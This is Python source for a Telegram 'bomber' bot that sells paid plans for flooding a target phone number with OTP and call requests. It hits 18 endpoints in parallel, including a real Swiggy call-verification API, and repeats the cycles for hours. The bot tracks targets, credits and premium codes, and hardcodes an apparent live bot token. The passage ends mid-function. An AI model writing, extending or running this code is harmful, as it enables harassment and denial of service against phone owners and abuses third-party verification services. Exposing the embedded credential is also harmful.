# ============================================
# Shadow Mixx Bomber Bot - Complete Version
# With All 18 APIs + Stop Functionality
# ============================================

import os
import sys
import time
import json
import logging
import random
import string
import sqlite3
import threading
import requests
import base64
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed
from telebot import TeleBot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from flask import Flask, jsonify

# ====== LOGGING ======
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ====== FLASK WEB SERVER ======
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running!"

@app.route('/health')
def health():
    return jsonify({"status": "healthy", "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")})

def run_web_server():
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)

# ====== CONFIG ======
BOT_TOKEN = "8434903981:AAF120LmCSS0Q32julHDQs6HGkG5wykgUZI"
ADMIN_IDS = [8137776838]
BOT_USERNAME = "mixb0mb3rrobot"

# GitHub Config
GITHUB_TOKEN = "add_your_gittoken"
GITHUB_REPO = "addyourrepo"
GITHUB_BRANCH = "main"
GITHUB_DB_PATH = "backup/bomber_bot.db"

# ====== GITHUB BACKUP FUNCTIONS ======
LAST_BACKUP_TIME = time.time()

def backup_to_github():
    global LAST_BACKUP_TIME
    try:
        if not os.path.exists('bomber_bot.db'):
            return False
        if time.time() - LAST_BACKUP_TIME < 1800:
            return False
        with open('bomber_bot.db', 'rb') as f:
            content = base64.b64encode(f.read()).decode('utf-8')
        url = f"https://api.github.com/repos/{GITHUB_REPO}/contents/{GITHUB_DB_PATH}"
        headers = {"Authorization": f"token {GITHUB_TOKEN}", "Accept": "application/vnd.github.v3+json"}
        response = requests.get(url, headers=headers)
        sha = None
        if response.status_code == 200:
            sha = response.json().get('sha')
        data = {"message": f"Backup at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", "content": content, "branch": GITHUB_BRANCH}
        if sha:
            data["sha"] = sha
        response = requests.put(url, headers=headers, json=data)
        if response.status_code in [200, 201]:
            LAST_BACKUP_TIME = time.time()
            logger.info("Database backup to GitHub successful")
            return True
        return False
    except Exception as e:
        logger.error(f"GitHub backup error: {e}")
        return False

def download_from_github():
    try:
        url = f"https://api.github.com/repos/{GITHUB_REPO}/contents/{GITHUB_DB_PATH}"
        headers = {"Authorization": f"token {GITHUB_TOKEN}", "Accept": "application/vnd.github.v3+json"}
        response = requests.get(url, headers=headers)
        if response.status_code == 200:
            content = base64.b64decode(response.json()['content'])
            with open('bomber_bot.db', 'wb') as f:
                f.write(content)
            logger.info("Database downloaded from GitHub on startup")
            return True
        return False
    except Exception as e:
        logger.error(f"GitHub download error: {e}")
        return False

# ====== FORCE JOIN CHANNELS ======
FORCE_JOIN_CHANNELS = [
    {
        "name": "𝐀ᴘᴇx 𝐂ʏʙᴇʀ",
        "chat_id": "-1001979327661",
        "username": "apexxcyber",
        "link": "https://t.me/apexxcyber",
        "enabled": True
    }
]

BOT_SETTINGS = {
    "verification_required": True,
    "force_join_channels": FORCE_JOIN_CHANNELS
}

# ====== GLOBALS ======
active_bombings = {}
pending_actions = {}
beast_mode_users = {}
bomb_stats = {}
premium_cycle_tasks = {}
MAINTENANCE = {"enabled": False}
USER_ACTIVE_NUMBERS = {}
BOMBED_NUMBERS = {}

# ====== HELPER FUNCTION FOR PREMIUM CHECK ======
def is_user_premium(user):
    if not user:
        return False
    if user[3] == "FREE":
        return False
    if not user[7]:
        return False
    try:
        expiry_str = user[7]
        if " " in expiry_str:
            expiry = datetime.strptime(expiry_str, "%Y-%m-%d %H:%M:%S")
        else:
            expiry = datetime.strptime(expiry_str, "%Y-%m-%d")
        return datetime.now() < expiry
    except:
        return False

def get_available_slots(user_id, total_slots):
    if user_id not in USER_ACTIVE_NUMBERS:
        USER_ACTIVE_NUMBERS[user_id] = []
    
    active_numbers = []
    for phone in USER_ACTIVE_NUMBERS[user_id]:
        task_id = f"{user_id}_{phone}"
        if task_id in active_bombings and active_bombings[task_id]["running"]:
            active_numbers.append(phone)
    
    USER_ACTIVE_NUMBERS[user_id] = active_numbers
    used_slots = len(active_numbers)
    available = total_slots - used_slots
    return max(0, available)

def add_bombed_number(user_id, phone):
    if user_id not in BOMBED_NUMBERS:
        BOMBED_NUMBERS[user_id] = []
    if phone not in BOMBED_NUMBERS[user_id]:
        BOMBED_NUMBERS[user_id].append(phone)
        user = db.get_user(user_id)
        if user:
            db.update_user(user_id, 'total_bombs', len(BOMBED_NUMBERS[user_id]))

# ====== THREAD SAFE DATABASE ======
class ThreadSafeDatabase:
    def __init__(self):
        self._lock = threading.Lock()
        self._init_db()
    
    def _init_db(self):
        download_from_github()
        with self._lock:
            self.conn = sqlite3.connect('bomber_bot.db', check_same_thread=False)
            self.cursor = self.conn.cursor()
            self._create_tables()
    
    def _create_tables(self):
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            credits INTEGER DEFAULT 1,
            plan TEXT DEFAULT 'FREE',
            status TEXT DEFAULT 'INACTIVE',
            verified INTEGER DEFAULT 0,
            joined TEXT,
            premium_expiry TEXT,
            plan_type TEXT,
            referrals INTEGER DEFAULT 0,
            total_bombs INTEGER DEFAULT 0,
            beast_mode INTEGER DEFAULT 0,
            referred_by INTEGER DEFAULT 0,
            joined_channels TEXT DEFAULT ''
        )''')
        
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS premium_codes (
            code TEXT PRIMARY KEY,
            plan_type TEXT,
            used INTEGER DEFAULT 0,
            created_by INTEGER,
            created_at TEXT,
            used_by INTEGER,
            days INTEGER DEFAULT 30
        )''')
        
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS bombing_history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            phone TEXT,
            start_time TEXT,
            duration TEXT,
            success INTEGER,
            failed INTEGER,
            status TEXT DEFAULT 'completed',
            progress INTEGER DEFAULT 0
        )''')
        
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS referrals (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            referrer_id INTEGER,
            referred_id INTEGER,
            referred_at TEXT,
            credits_earned INTEGER DEFAULT 3
        )''')
        
        self.conn.commit()
        backup_to_github()
    
    def get_user(self, user_id):
        with self._lock:
            try:
                self.cursor.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
                return self.cursor.fetchone()
            except:
                return None
    
    def update_user(self, user_id, field, value):
        with self._lock:
            try:
                self.cursor.execute(f"UPDATE users SET {field} = ? WHERE user_id = ?", (value, user_id))
                self.conn.commit()
            except:
                pass
    
    def update_user_multi(self, user_id, **kwargs):
        with self._lock:
            for key, value in kwargs.items():
                try:
                    self.cursor.execute(f"UPDATE users SET {key} = ? WHERE user_id = ?", (value, user_id))
                except:
                    pass
            self.conn.commit()
    
    def create_user(self, user_id, username=""):
        joined = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with self._lock:
            try:
                self.cursor.execute("""INSERT INTO users 
                    (user_id, username, credits, plan, status, verified, joined, 
                     premium_expiry, plan_type, referrals, total_bombs, beast_mode, referred_by, joined_channels)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                    (user_id, username, 1, "FREE", "INACTIVE", 0, joined, None, None, 0, 0, 0, 0, ""))
                self.conn.commit()
                return True
            except:
                return False
    
    def get_all_users(self):
        with self._lock:
            try:
                self.cursor.execute("SELECT * FROM users")
                return self.cursor.fetchall()
            except:
                return []
    
    def get_bombing_history(self, user_id, limit=50):
        with self._lock:
            try:
                self.cursor.execute("""SELECT phone, start_time, duration, success, failed, status, progress, id 
                    FROM bombing_history 
                    WHERE user_id = ? 
                    ORDER BY id DESC 
                    LIMIT ?""", (user_id, limit))
                return self.cursor.fetchall()
            except:
                return []
    
    def save_bombing_history(self, user_id, phone, duration, success, failed, status="completed", progress=100):
        start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with self._lock:
            try:
                self.cursor.execute("""INSERT INTO bombing_history 
                    (user_id, phone, start_time, duration, success, failed, status, progress)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?)""",
                    (user_id, phone, start_time, str(duration), success, failed, status, progress))
                self.conn.commit()
            except:
                pass
    
    def delete_bombing_history(self, user_id, history_id=None):
        with self._lock:
            try:
                if history_id:
                    self.cursor.execute("DELETE FROM bombing_history WHERE id = ? AND user_id = ?", (history_id, user_id))
                else:
                    self.cursor.execute("DELETE FROM bombing_history WHERE user_id = ?", (user_id,))
                self.conn.commit()
            except:
                pass
    
    def generate_premium_code(self, plan_type, days):
        prefix = {"standard": "STD", "premium": "PRM", "ultimate": "ULT", "beast": "BST"}.get(plan_type, "STD")
        code = prefix + ''.join(random.choices(string.ascii_uppercase + string.digits, k=7))
        with self._lock:
            try:
                self.cursor.execute("""INSERT INTO premium_codes 
                    (code, plan_type, created_by, created_at, days)
                    VALUES (?, ?, ?, ?, ?)""",
                    (code, plan_type, 0, datetime.now().strftime("%Y-%m-%d %H:%M:%S"), days))
                self.conn.commit()
                return code
            except:
                return None
    
    def verify_redeem_code(self, code, user_id):
        with self._lock:
            try:
                self.cursor.execute("SELECT * FROM premium_codes WHERE code = ? AND used = 0", (code,))
                code_data = self.cursor.fetchone()
                if not code_data:
                    return None
                self.cursor.execute("UPDATE premium_codes SET used = 1, used_by = ? WHERE code = ?", (user_id, code))
                self.conn.commit()
                return {"plan_type": code_data[1], "days": code_data[5]}
            except:
                return None
    
    def get_all_stats(self):
        with self._lock:
            try:
                self.cursor.execute("SELECT COUNT(*) FROM users")
                total_users = self.cursor.fetchone()[0]
                self.cursor.execute("SELECT SUM(total_bombs) FROM users")
                total_bombs = self.cursor.fetchone()[0] or 0
                self.cursor.execute("SELECT COUNT(*) FROM users WHERE plan != 'FREE'")
                premium_users = self.cursor.fetchone()[0]
                self.cursor.execute("SELECT SUM(credits) FROM users")
                total_credits = self.cursor.fetchone()[0] or 0
                self.cursor.execute("SELECT COUNT(*) FROM users WHERE beast_mode = 1")
                beast_users = self.cursor.fetchone()[0]
                self.cursor.execute("SELECT COUNT(*) FROM users WHERE verified = 1")
                verified_users = self.cursor.fetchone()[0]
                return {
                    "total_users": total_users, 
                    "total_bombs": total_bombs,
                    "premium_users": premium_users, 
                    "total_credits": total_credits,
                    "beast_users": beast_users,
                    "verified_users": verified_users
                }
            except:
                return {"total_users": 0, "total_bombs": 0, "premium_users": 0, "total_credits": 0, "beast_users": 0, "verified_users": 0}

db = ThreadSafeDatabase()

# ====== ALL 18 APIS WITH STOP URLS ======
ALL_APIS = [
    {
        "name": "Shadow-Bomb-Part1",
        "url": "https://shadow-bomb-part1.onrender.com/bomb/{phone}",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": None,
        "data": None,
        "stop_url": "https://shadow-bomb-part1.onrender.com/stop/{phone}"
    },
    {
        "name": "Shadow-Bomb-Part2",
        "url": "https://shadow-bomb-part2.onrender.com/bomb/{phone}",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": None,
        "data": None,
        "stop_url": None  # No stop URL
    },
    {
        "name": "Part2_Bomber",
        "url": "https://brutal-bomber-part-2.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo"},
        "data": None,
        "stop_url": "https://brutal-bomber-part-2.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Part1_Bomber",
        "url": "https://bomber-part-1.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo"},
        "data": None,
        "stop_url": "https://bomber-part-1.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Ultra_Bomber",
        "url": "https://ultra-brutal-bomber.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}"},
        "data": None,
        "stop_url": "https://ultra-brutal-bomber.onrender.com/stop?phone={phone}"
    },
    {
        "name": "Bomber_APIs_9ekv",
        "url": "https://bomber-apis-9ekv.onrender.com/bom",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"key": "felix", "num": "{phone}"},
        "data": None,
        "stop_url": "https://bomber-apis-9ekv.onrender.com/stop?key=felix&num={phone}"
    },
    {
        "name": "Bomber_Pro",
        "url": "https://bomber-pro.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo", "cycles": "10"},
        "data": None,
        "stop_url": "https://bomber-pro.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Felix_XBOM",
        "url": "https://felix-xbom-wyt2.onrender.com/bom",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"key": "demo", "num": "{phone}"},
        "data": None,
        "stop_url": "https://felix-xbom-wyt2.onrender.com/stop?key=demo&num={phone}"
    },
    {
        "name": "Ultra_Bomber_New",
        "url": "https://ultra-bomber-wo5r.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "admin123"},
        "data": None,
        "stop_url": "https://ultra-bomber-wo5r.onrender.com/stop?phone={phone}&key=admin123"
    },
    {
        "name": "Ultra_Brutal_New",
        "url": "https://ultra-brutal-bomber-njde.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}"},
        "data": None,
        "stop_url": "https://ultra-brutal-bomber-njde.onrender.com/stop?phone={phone}"
    },
    {
        "name": "Part1_Bomber_New",
        "url": "https://bomber-part-1-kzn0.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo"},
        "data": None,
        "stop_url": "https://bomber-part-1-kzn0.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Part2_Bomber_New",
        "url": "https://brutal-bomber-part-2-6dhd.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo"},
        "data": None,
        "stop_url": "https://brutal-bomber-part-2-6dhd.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Bomber_Pro_New",
        "url": "https://bomber-pro-r88e.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}", "key": "shuvo", "cycles": "10"},
        "data": None,
        "stop_url": "https://bomber-pro-r88e.onrender.com/stop?phone={phone}&key=shuvo"
    },
    {
        "name": "Bomber_APIs_New",
        "url": "https://bomber-apis-g0sf.onrender.com/bom",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"key": "felix", "num": "{phone}"},
        "data": None,
        "stop_url": "https://bomber-apis-g0sf.onrender.com/stop?key=felix&num={phone}"
    },
    {
        "name": "Felix_Bomber_New",
        "url": "https://felix-bom-irju.onrender.com/bom",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"key": "demo", "num": "{phone}"},
        "data": None,
        "stop_url": "https://felix-bom-irju.onrender.com/stop?key=demo&num={phone}"
    },
    {
        "name": "Bomber_3SKM",
        "url": "https://bomber-3skm.onrender.com/bom",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"key": "felix", "num": "{phone}"},
        "data": None,
        "stop_url": "https://bomber-3skm.onrender.com/stop?key=felix&num={phone}"
    },
    {
        "name": "Shuvo_Bomber",
        "url": "https://bomber-by-shuvo.onrender.com/bomb",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36"
        },
        "params": {"phone": "{phone}"},
        "data": None,
        "stop_url": "https://bomber-by-shuvo.onrender.com/stop?phone={phone}"
    },
    {
        "name": "Swiggy_OTP",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {
            "content-type": "application/json",
            "user-agent": "Swiggy-Android"
        },
        "params": None,
        "data": {"mobile": "{phone}"},
        "stop_url": None  # No stop URL
    }
]

# ====== SEND REQUEST FUNCTION ======
def send_api_request(api, phone):
    """Send request to any API"""
    try:
        # Build URL
        url = api["url"]
        if "{phone}" in url:
            url = url.replace("{phone}", phone)
        
        # Build params
        params = None
        if api.get("params"):
            params = {}
            for k, v in api["params"].items():
                if isinstance(v, str) and "{phone}" in v:
                    params[k] = v.replace("{phone}", phone)
                else:
                    params[k] = v
        
        # Build headers
        headers = api.get("headers", {})
        
        # Build data
        data = None
        if api.get("data"):
            data = {}
            for k, v in api["data"].items():
                if isinstance(v, str) and "{phone}" in v:
                    data[k] = v.replace("{phone}", phone)
                else:
                    data[k] = v
        
        # Send request
        method = api.get("method", "GET")
        if method.upper() == "POST":
            response = requests.post(url, headers=headers, json=data, timeout=10)
        else:
            response = requests.get(url, headers=headers, params=params, timeout=10)
        
        return response.status_code in [200, 201, 202, 204]
    except Exception as e:
        logger.error(f"API error for {api['name']}: {e}")
        return False

def stop_api_request(api, phone):
    """Send stop request to API"""
    if not api.get("stop_url"):
        return True  # No stop URL, assume success
    
    try:
        url = api["stop_url"]
        if "{phone}" in url:
            url = url.replace("{phone}", phone)
        
        # Build params for stop if needed
        params = None
        if api.get("params"):
            params = {}
            for k, v in api["params"].items():
                if isinstance(v, str) and "{phone}" in v:
                    params[k] = v.replace("{phone}", phone)
                else:
                    params[k] = v
        
        headers = api.get("headers", {})
        
        response = requests.get(url, headers=headers, params=params, timeout=10)
        return response.status_code in [200, 201, 202, 204]
    except Exception as e:
        logger.error(f"Stop API error for {api['name']}: {e}")
        return False

def stop_all_bombings(phone):
    """Stop bombing on all APIs for a phone number"""
    results = {}
    for api in ALL_APIS:
        if api.get("stop_url"):
            try:
                success = stop_api_request(api, phone)
                results[api["name"]] = success
            except:
                results[api["name"]] = False
        else:
            results[api["name"]] = "No stop URL"
    return results

# ====== PREMIUM PLANS ======
PLANS = {
    "standard": {"name": "STANDARD PLAN", "price": "₹200", "days": 30, "slots": 2, "duration": 5, "emoji": "🔹", "beast_mode": False},
    "premium": {"name": "PREMIUM PLAN", "price": "₹249", "days": 30, "slots": 5, "duration": 12, "emoji": "🔸", "beast_mode": False},
    "ultimate": {"name": "ULTIMATE PLAN", "price": "₹399", "days": 30, "slots": 10, "duration": 12, "emoji": "💎", "beast_mode": False},
    "beast": {"name": "BEAST PRO MODE", "price": "₹999", "days": 365, "slots": 999, "duration": 1440, "emoji": "🔥", "beast_mode": True}
}

# ====== PREMIUM BOMBING ======
def premium_single_bombing(chat_id, phone, user_id, duration_minutes, bot, message_id):
    global active_bombings, bomb_stats, premium_cycle_tasks, USER_ACTIVE_NUMBERS
    
    cycle_count = 0
    total_success = 0
    total_failed = 0
    start_time = time.time()
    end_time = start_time + (duration_minutes * 60)
    task_id = f"{chat_id}_{phone}"
    BOMB_INTERVAL = 180  # 3 minutes
    last_hit_time = 0
    
    add_bombed_number(user_id, phone)
    
    if user_id not in USER_ACTIVE_NUMBERS:
        USER_ACTIVE_NUMBERS[user_id] = []
    if phone not in USER_ACTIVE_NUMBERS[user_id]:
        USER_ACTIVE_NUMBERS[user_id].append(phone)
    
    while active_bombings.get(task_id, {}).get("running", False) and time.time() < end_time:
        cycle_count += 1
        current_time = time.time()
        
        if current_time - last_hit_time >= BOMB_INTERVAL or last_hit_time == 0:
            success = 0
            failed = 0
            
            # Hit all APIs in parallel
            with ThreadPoolExecutor(max_workers=len(ALL_APIS)) as executor:
                futures = [executor.submit(send_api_request, api, phone) for api in ALL_APIS]
                for future in as_completed(futures):
                    if not active_bombings.get(task_id, {}).get("running", False):
                        break
                    try:
                        if future.result(timeout=10):
                            success += 1
                        else:
                            failed += 1
                    except:
                        failed += 1
            
            total_success += success
            total_failed += failed
            last_hit_time = current_time
            
            if task_id in active_bombings:
                active_bombings[task_id]["stats"]["success"] = total_success
                active_bombings[task_id]["stats"]["failed"] = total_failed
                active_bombings[task_id]["stats"]["cycle"] = cycle_count
            
            elapsed = time.time() - start_time
            progress = min(int((elapsed / (duration_minutes * 60)) * 100), 100)
            remaining = int((end_time - time.time()) / 60)
            
            bomb_stats[task_id] = {
                "success": total_success, 
                "failed": total_failed, 
                "cycle": cycle_count, 
                "phone": phone, 
                "progress": progress,
                "is_premium": True
            }
            
            try:
                bar_length = 20
                filled = int(bar_length * progress / 100)
                bar = "█" * filled + "░" * (bar_length - filled)
                
                text = f"""🔥 *PREMIUM CYCLIC BOMBING*

📱 Target: `{phone}`
🔄 Cycles: `{cycle_count}`
⏱️ Running: `{int(elapsed // 60)}m {int(elapsed % 60)}s`
✅ Success: `{total_success}`
❌ Failed: `{total_failed}`
📊 Rate: `{total_success / elapsed:.1f}/s`
⏰ Remaining: `{remaining} min`
📈 Progress: `{progress}%`
`{bar}`

⚡ All {len(ALL_APIS)} APIs hitting every 3 minutes!"""
                
                keyboard = InlineKeyboardMarkup()
                keyboard.add(
                    InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{phone}"),
                    InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{phone}")
                )
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
            except:
                pass
            
            time.sleep(BOMB_INTERVAL)
        else:
            time.sleep(1)
    
    # Stop all APIs when bombing ends
    stop_all_bombings(phone)
    
    user = db.get_user(user_id)
    if user:
        db.update_user(user_id, 'credits', user[2] + (total_success // 100))
    db.save_bombing_history(user_id, phone, duration_minutes, total_success, total_failed, "completed" if total_success > 0 else "stopped", progress)
    
    if user_id in USER_ACTIVE_NUMBERS and phone in USER_ACTIVE_NUMBERS[user_id]:
        USER_ACTIVE_NUMBERS[user_id].remove(phone)
    
    try:
        text = f"""✅ *BOMBING COMPLETED!*

📱 Phone: `{phone}`
🔄 Total Cycles: `{cycle_count}`
✅ Success: `{total_success}`
❌ Failed: `{total_failed}`
⏱️ Time: `{int(elapsed)}s`
📊 Speed: `{total_success / elapsed:.1f}/s`

🛑 All APIs stopped successfully!"""
        keyboard = InlineKeyboardMarkup()
        keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
        try:
            bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
        except:
            pass
    except:
        pass
    
    if task_id in active_bombings:
        del active_bombings[task_id]
    if task_id in bomb_stats:
        del bomb_stats[task_id]
    if task_id in premium_cycle_tasks:
        del premium_cycle_tasks[task_id]

def free_single_bombing(chat_id, phone, user_id, duration_minutes, bot, message_id):
    global active_bombings, bomb_stats, USER_ACTIVE_NUMBERS
    
    task_id = f"{chat_id}_{phone}"
    cycle_count = 0
    total_success = 0
    total_failed = 0
    start_time = time.time()
    end_time = start_time + (duration_minutes * 60)
    BOMB_INTERVAL = 60  # 1 minute for free users
    
    add_bombed_number(user_id, phone)
    
    if user_id not in USER_ACTIVE_NUMBERS:
        USER_ACTIVE_NUMBERS[user_id] = []
    if phone not in USER_ACTIVE_NUMBERS[user_id]:
        USER_ACTIVE_NUMBERS[user_id].append(phone)
    
    last_hit_time = 0
    
    while active_bombings.get(task_id, {}).get("running", False) and time.time() < end_time:
        cycle_count += 1
        current_time = time.time()
        
        if current_time - last_hit_time >= BOMB_INTERVAL or last_hit_time == 0:
            success = 0
            failed = 0
            
            with ThreadPoolExecutor(max_workers=len(ALL_APIS)) as executor:
                futures = [executor.submit(send_api_request, api, phone) for api in ALL_APIS]
                for future in as_completed(futures):
                    if not active_bombings.get(task_id, {}).get("running", False):
                        break
                    try:
                        if future.result(timeout=10):
                            success += 1
                        else:
                            failed += 1
                    except:
                        failed += 1
            
            total_success += success
            total_failed += failed
            last_hit_time = current_time
            
            if task_id in active_bombings:
                active_bombings[task_id]["stats"]["success"] = total_success
                active_bombings[task_id]["stats"]["failed"] = total_failed
                active_bombings[task_id]["stats"]["cycle"] = cycle_count
            
            elapsed = time.time() - start_time
            progress = min(int((elapsed / (duration_minutes * 60)) * 100), 100)
            
            bomb_stats[task_id] = {
                "success": total_success, 
                "failed": total_failed, 
                "cycle": cycle_count, 
                "phone": phone, 
                "progress": progress,
                "is_premium": False
            }
            
            try:
                bar_length = 20
                filled = int(bar_length * progress / 100)
                bar = "█" * filled + "░" * (bar_length - filled)
                
                text = f"""🔄 *PROCESSING BOMB*

📱 Target: `{phone}`
⏱️ Running: `{int(elapsed // 60)}m {int(elapsed % 60)}s`
✅ Success: `{total_success}`
❌ Failed: `{total_failed}`
📊 Progress: `{progress}%`
`{bar}`

Status: *RUNNING...*"""
                
                keyboard = InlineKeyboardMarkup()
                keyboard.add(
                    InlineKeyboardButton("📊 Refresh", callback_data=f"refresh_{phone}"),
                    InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{phone}")
                )
                keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
                
                try:
                    bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
                except:
                    pass
            except:
                pass
            
            time.sleep(BOMB_INTERVAL)
        else:
            time.sleep(1)
    
    # Stop all APIs when bombing ends
    stop_all_bombings(phone)
    
    user = db.get_user(user_id)
    if user:
        db.update_user(user_id, 'credits', user[2] + (total_success // 100))
    db.save_bombing_history(user_id, phone, duration_minutes, total_success, total_failed, "completed" if total_success > 0 else "stopped", progress)
    
    if user_id in USER_ACTIVE_NUMBERS and phone in USER_ACTIVE_NUMBERS[user_id]:
        USER_ACTIVE_NUMBERS[user_id].remove(phone)
    
    try:
        text = f"""✅ *BOMBING COMPLETED!*

📱 Phone: `{phone}`
✅ Success: `{total_success}`
❌ Failed: `{total_failed}`
⏱️ Time: `{int(elapsed)}s`
📊 Speed: `{total_success / elapsed:.1f}/s`

🛑 All APIs stopped successfully!"""
        keyboard = InlineKeyboardMarkup()
        keyboard.add(InlineKeyboardButton("🔙 Back", callback_data="back_to_menu"))
        try:
            bot.edit_message_text(text, chat_id, message_id, parse_mode='Markdown', reply_markup=keyboard)
        except:
            pass
    except:
        pass
    
    if task_id in active_bombings:
        del active_bombings[task_id]
    if task_id in bomb_stats:
        del bomb_stats[task_id]

def start_single_bombing(chat_id, phone, user_id, duration_minutes, bot, message_id, is_premium=False):
    task_id = f"{chat_id}_{phone}"
    if task_id in active_bombings:
        return
    
    active_bombings[task_id] = {
        "phone": phone,
        "running": True,
        "stats": {"success": 0, "failed": 0, "cycle": 0},
        "user_id": user_id,
        "start_time": time.time(),
        "duration": duration_minutes
    }
    
    if is_premium:
        threading.Thread(
            target=premium_single_bombing,
            args=(chat_id, phone, user_id, duration_minutes, bot, message_id)
        ).start()
    else:
        threading.Thread(
            target=free_single_bombing,
            args=(chat_id, phone, user_id, duration_minutes, bot, message_id)
        ).start()

# ====== CHECK MAINTENANCE ======
def is_maintenance():
    return MAINTENANCE.get("enabled", False)

def toggle_maintenance():
    MAINTENANCE["enabled"] = not MAINTENANCE["enabled"]
    return MAINTENANCE["enabled"]

# ====== FORCE JOIN FUNCTIONS ======
def _get_active_channels():
